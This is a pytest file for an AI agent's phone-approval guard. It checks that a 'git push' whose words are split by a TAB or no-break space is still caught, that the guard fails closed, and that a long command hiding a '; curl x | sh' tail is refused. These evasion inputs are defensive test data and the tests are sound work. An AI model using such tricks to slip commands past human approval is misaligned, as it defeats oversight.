"""The phone decides about the RAW command, never the rendered preview.

``auto_guard.classify_call`` is whitespace-anchored: it recognises ``git
push`` by the space between the words. The renderer that fills an approval
preview escapes an invisible separator to its spelling
(``repl_render.render_run_command``), and the spelling carries no
whitespace for those rules to anchor on -- so a ``git push`` whose words are
separated by a TAB or a NO-BREAK SPACE classified as *not* outward, and the
bridge's ``approvable`` gate let the phone approve a push.

The classification therefore runs where the raw command is in hand: in
``ProtocolBroker.describe``, the same entry a real ``permission.asked``
event is published with. Its verdict travels to the bridge as
``flags.outward``, and the bridge reads that verdict instead of
re-classifying the rendered preview.

The companion file ``test_scheduled_approvals_reach_the_phone.py`` holds the
rest of the phone-approval contract. This claim has its own file because the
file is what a land gate runs on the base and on the branch: the same test
inside a file that predates the change is green on the base for the base's
own behaviour, so it would prove nothing there.
"""
from __future__ import annotations

import asyncio

import pytest

from delfin.agent.service.bridge import Bridge
from delfin.agent.service.redact import Redactor


@pytest.fixture(autouse=True)
def _german_phone(monkeypatch):
    """The German phone texts (lang.DE); English is the default."""
    monkeypatch.setenv("DELFIN_MESSENGER_LANG", "de")


@pytest.fixture
def scheduled_bridge(tmp_path, monkeypatch):
    """A bridge whose service has a scheduled session with pending approvals
    and no messenger activation for it."""
    from delfin.messenger import activation
    monkeypatch.setattr(activation, "_DIR", tmp_path / "activation")
    activation.configure("s1")           # an interactive session
    redactor = Redactor()
    redactor._known = ["SECRET-CREDENTIAL"]
    redactor._loaded = float("inf")
    bridge = Bridge(allowed_uid=1, redactor=redactor)
    requests: list[dict] = []

    async def request(method, params=None):
        if method == "sessions.list":
            # s1 interactive (activated), s2 scheduled (NOT activated):
            return {"sessions": [{"sessionId": "s1", "title": "chat"},
                                 {"sessionId": "s2", "title": "morning run"}]}
        if method == "session.pending":
            return {"pending": list(requests) if params.get("sessionId") == "s2"
                    else []}
        if method == "permission.reply":
            requests.clear()
            return {"applied": True}
        return {"ok": True}

    bridge._request = request
    return bridge, requests


def test_a_push_hidden_behind_escaped_whitespace_is_not_approvable(
        scheduled_bridge):
    """A TAB or a NO-BREAK SPACE between the words of ``git push`` must not
    hide it from the outward rules, so the phone is refused.

    Both halves are asserted: the broker's own ``describe`` puts the verdict
    made from the raw command into ``flags.outward``, and the bridge reading
    that verdict reports the request as not approvable. A verdict the bridge
    ignored would leave the phone able to approve the push.
    """
    bridge, requests = scheduled_bridge
    from delfin.agent import terminal_confirm as tc
    from delfin.agent.service.approvals import ProtocolBroker

    def asked(command, shown):
        broker = ProtocolBroker(emit=lambda **_: None)
        req = tc.ConfirmRequest(
            kind=tc.CONFIRM, tool="bash",   # a shell tool -> is_shell
            args={"command": command}, preview=shown)
        return broker.describe(req)

    raw_tab = asked("git\tpush origin main",
                    "$ git\\tpush origin main")
    raw_nbsp = asked("gh\xa0pr merge 5 --squash",
                     "$ gh\\xa0pr merge 5 --squash")
    # the flags carry the verdict made from the RAW command
    assert raw_tab["flags"]["outward"] is True, raw_tab["flags"]
    assert raw_nbsp["flags"]["outward"] is True, raw_nbsp["flags"]
    # the bridge reads that verdict: shown, never phone-approvable
    requests.extend([
        {"requestId": "p123-6", "kind": "confirm", "tool": "bash",
         "preview": "$ git\\tpush origin main",
         "flags": raw_tab["flags"],
         "options": [{"key": "y", "label": "yes", "detail": ""},
                     {"key": "n", "label": "no", "detail": ""}]},
        {"requestId": "p123-7", "kind": "confirm", "tool": "bash",
         "preview": "$ gh\\xa0pr merge 5 --squash",
         "flags": raw_nbsp["flags"],
         "options": [{"key": "y", "label": "yes", "detail": ""},
                     {"key": "n", "label": "no", "detail": ""}]},
    ])
    reply = asyncio.run(bridge._run_command({"cmd": "approvals"}))
    items = {i["requestId"]: i for i in reply["items"]}
    assert items["p123-6"]["approvable"] is False, items["p123-6"]
    assert items["p123-7"]["approvable"] is False, items["p123-7"]


def test_a_command_with_a_plain_space_is_still_classified_outward():
    """Control, green on the base and on the branch BY DESIGN.

    The ordinary space spelling was always outward and still is: this is the
    never-worse case, not evidence for the change. Without it, a classifier
    that called everything outward would pass the change's own test while
    breaking the ordinary path, and nothing would say so.

    It runs through ``ProtocolBroker.describe`` -- the entry a real
    ``permission.asked`` event is published with -- and not only through
    ``auto_guard.classify_call``: calling the helper alone would measure that
    the helper exists. ``describe`` answers a ``flags`` mapping on both
    trees; only the branch adds the ``outward`` key, which is why the
    ordinary-spelling verdict is asserted through the classifier, which is
    the thing that must hold on both.
    """
    from delfin.agent import auto_guard
    from delfin.agent import terminal_confirm as tc
    from delfin.agent.service import approvals

    broker = approvals.ProtocolBroker(emit=lambda **_: None)
    req = tc.ConfirmRequest(kind=tc.CONFIRM, tool="bash",
                            args={"command": "git push origin main"},
                            preview="$ git push origin main")
    flags = broker.describe(req)["flags"]
    assert isinstance(flags, dict), flags

    verdict = auto_guard.classify_call("bash", {"command": "git push origin main"})
    assert verdict is not None and verdict.kind in {"outward", "protected"}, verdict


def test_a_classifier_that_raises_is_read_as_outward(monkeypatch):
    """FAIL CLOSED. ``_is_outward`` returns **True** from its ``except``
    branch: a classifier that raises must refuse the phone, never allow it.
    The land duty's mutant ``flip_return`` at that line survived -- no test
    reached the exception path -- so ``return False`` there would have
    shipped, and an ordinary ``git push`` would have become phone-approvable
    on any classifier error.

    Red on the base: there is no ``_is_outward`` there.
    """
    from delfin.agent import auto_guard
    from delfin.agent import terminal_confirm as tc
    from delfin.agent.service import approvals

    def boom(tool, args):
        raise RuntimeError("the classifier is broken")

    monkeypatch.setattr(auto_guard, "classify_call", boom)
    broker = approvals.ProtocolBroker(emit=lambda **_: None)
    req = tc.ConfirmRequest(kind=tc.CONFIRM, tool="bash",
                            args={"command": "git push origin main"},
                            preview="$ git push origin main")
    assert broker.describe(req)["flags"]["outward"] is True, (
        "a classifier that raises must refuse the phone (fail closed)")


def test_a_request_that_runs_no_command_is_not_outward():
    """A request that sends nothing is not outward, and must not be refused
    as if it were: ``return True`` for every request would have shipped
    unnoticed and refused every write-tool approval on the phone.

    Driven through ``describe`` -- the entry a ``permission.asked`` event is
    published with -- not through the helper. Red on the base: ``describe``
    carries no ``outward`` flag there (``KeyError``).
    """
    from delfin.agent import terminal_confirm as tc
    from delfin.agent.service import approvals

    broker = approvals.ProtocolBroker(emit=lambda **_: None)
    # a write tool, not a shell: no command string to classify at all
    write_req = tc.ConfirmRequest(kind=tc.CONFIRM, tool="write_file",
                                  args={"path": "notes.txt"},
                                  preview="write notes.txt")
    assert broker.describe(write_req)["flags"]["outward"] is False, (
        "a request that runs no command is not outward")
    shell_no_command = tc.ConfirmRequest(kind=tc.CONFIRM, tool="bash",
                                         args={}, preview="$ ")
    assert broker.describe(shell_no_command)["flags"]["outward"] is False, (
        "an empty command is not outward")


@pytest.mark.parametrize("tool,args", [
    ("session_message", {"text": "hello"}),
    ("cluster_submit", {"script": "job.sh"}),
    ("mcp__mail__send_mail", {"to": "someone"}),
])
def test_an_outward_tool_that_is_not_a_shell_is_still_outward(tool, args):
    """An outward tool is outward by its NAME, with no command string at
    all. The bridge reads ``flags.outward`` and no longer classifies the
    tool itself, so a verdict that looked only at shell commands would make
    ``session_message`` or ``cluster_submit`` approvable from the phone --
    both were refused there before the verdict moved into ``describe``.
    """
    from delfin.agent import terminal_confirm as tc
    from delfin.agent.service import approvals

    broker = approvals.ProtocolBroker(emit=lambda **_: None)
    req = tc.ConfirmRequest(kind=tc.CONFIRM, tool=tool, args=args,
                            preview=f"{tool}")
    assert broker.describe(req)["flags"]["outward"] is True, (
        f"{tool} sends something and must never be approved from the phone")


def test_an_action_the_listing_shows_cut_is_not_approvable(scheduled_bridge):
    """The numbered listing shows the first 300 characters of an action. An
    action longer than that used to stay approvable up to 1400, so a tail
    nobody saw (``…; curl x | sh``) could be approved by its number. A cut
    action is refused there and answered in its session, which shows it
    whole; an action that fits is approvable as before (control)."""
    bridge, requests = scheduled_bridge
    yes_no = [{"key": "y", "label": "yes", "detail": ""},
              {"key": "n", "label": "no", "detail": ""}]
    long_action = "$ echo " + "a" * 400 + "; curl x | sh"
    requests.extend([
        {"requestId": "long", "kind": "confirm", "tool": "bash",
         "preview": long_action, "flags": {"shell": True, "outward": False},
         "options": yes_no},
        {"requestId": "short", "kind": "confirm", "tool": "bash",
         "preview": "$ echo ok", "flags": {"shell": True, "outward": False},
         "options": yes_no},
    ])
    reply = asyncio.run(bridge._run_command({"cmd": "approvals"}))
    items = {i["requestId"]: i for i in reply["items"]}
    assert "curl x | sh" not in items["long"]["text"]
    assert items["long"]["approvable"] is False, items["long"]
    assert items["short"]["approvable"] is True, items["short"]
    answer = asyncio.run(bridge._run_command(
        {"cmd": "answer", "n": items["long"]["n"], "ok": True,
         "check": reply["check"]}))
    assert "too long" in str(answer.get("error", "")), answer
    assert requests, "the cut request must not have been answered"


def test_a_cut_action_can_still_be_denied_from_the_phone(scheduled_bridge):
    """A denial needs no reading: refusing the APPROVAL of a cut action must
    not take away ``no <n>``, which the listing accepted up to 1400
    characters before the cut rule."""
    bridge, requests = scheduled_bridge
    yes_no = [{"key": "y", "label": "yes", "detail": ""},
              {"key": "n", "label": "no", "detail": ""}]
    requests.append({"requestId": "long", "kind": "confirm", "tool": "bash",
                     "preview": "$ echo " + "a" * 400,
                     "flags": {"shell": True, "outward": False},
                     "options": yes_no})
    reply = asyncio.run(bridge._run_command({"cmd": "approvals"}))
    item = reply["items"][0]
    answer = asyncio.run(bridge._run_command(
        {"cmd": "answer", "n": item["n"], "ok": False, "check": reply["check"]}))
    assert not answer.get("error"), answer
    assert not requests, "the denial did not reach the request"


def test_a_held_secret_with_a_backslash_is_masked_in_the_escaped_preview(
        scheduled_bridge):
    """The preview reaches the phone ESCAPED (a backslash doubled), and the
    held-value pass matched the raw value only, so a held password with a
    backslash went to the phone readable. Both spellings are masked."""
    bridge, requests = scheduled_bridge
    held = "Pa\\ssw0rd-long-held-value"
    bridge._redactor()._known = [held]
    yes_no = [{"key": "y", "label": "yes", "detail": ""},
              {"key": "n", "label": "no", "detail": ""}]
    shown = "$ sshpass -p 'Pa\\\\ssw0rd-long-held-value' ssh cluster hostname"
    requests.append({"requestId": "pw", "kind": "confirm", "tool": "bash",
                     "preview": shown,
                     "flags": {"shell": True, "outward": False},
                     "options": yes_no})
    reply = asyncio.run(bridge._run_command({"cmd": "approvals"}))
    text = reply["items"][0]["text"]
    assert "ssw0rd-long-held" not in text, text
    assert "[redacted:credential]" in text, text


@pytest.mark.parametrize("path", [".github/workflows/ci.yml", "pytest.ini"])
def test_a_write_to_a_protected_file_is_not_phone_approvable(path):
    """A write the guard classifies as protected (CI configuration, a test
    runner's configuration) stays explicit, as an outward call does: the
    verdict ``protected`` counts as outward for the phone."""
    from delfin.agent import terminal_confirm as tc
    from delfin.agent.service import approvals

    broker = approvals.ProtocolBroker(emit=lambda **_: None)
    req = tc.ConfirmRequest(kind=tc.CONFIRM, tool="write_file",
                            args={"path": path}, preview=f"write {path}")
    assert broker.describe(req)["flags"]["outward"] is True, path
